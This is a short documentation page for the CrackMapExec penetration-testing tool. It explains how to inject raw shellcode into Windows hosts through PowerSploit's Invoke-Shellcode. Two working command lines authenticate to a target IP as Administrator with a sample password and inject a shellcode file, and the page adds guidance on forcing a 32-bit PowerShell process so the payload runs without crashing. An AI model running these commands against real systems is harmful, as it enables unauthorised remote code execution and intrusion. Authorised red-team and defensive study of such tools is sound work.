#Shellcode Injection
CrackMapExec automates injecting shellcode in memory using PowerSploit's ```Invoke-Shellcode``` script, in the following example we're injecting raw shellcode located in the ```shellcode.bin``` file:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject shellcode --path ~/shellcode.bin
```
#Dealing with System Architectures (Important! Please read!)
CrackMapExec (or the underlying PowerSploit script for that matter) has no way of detecting if the architecture of the PowerShell process and the shellcode you're injecting match.
By default, on a 64-bit Windows system a 64-bit PowerShell process is created which will crash if you inject 32-bit shellcode and vice-versa. Unless you're injecting 64-bit shellcode, you should always use the ```--force-ps32``` flag when targeting a 64-bit OS to create a 32-bit PowerShell process.

Example:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --force-ps32 --inject shellcode --path ~/shellcode.bin
```